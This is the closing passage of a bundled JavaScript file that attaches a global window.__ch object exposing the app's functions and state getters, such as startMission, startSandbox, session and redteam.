  window.__ch = { startDaily, openProfile, progression, get campaign() {
    return campaign;
  }, runTour, startMission, startSandbox, startLive, byId: byId2, openGlossary, get session() {
    return session;
  }, get wm() {
    return wm;
  }, get redteam() {
    return redteam;
  } };
})();
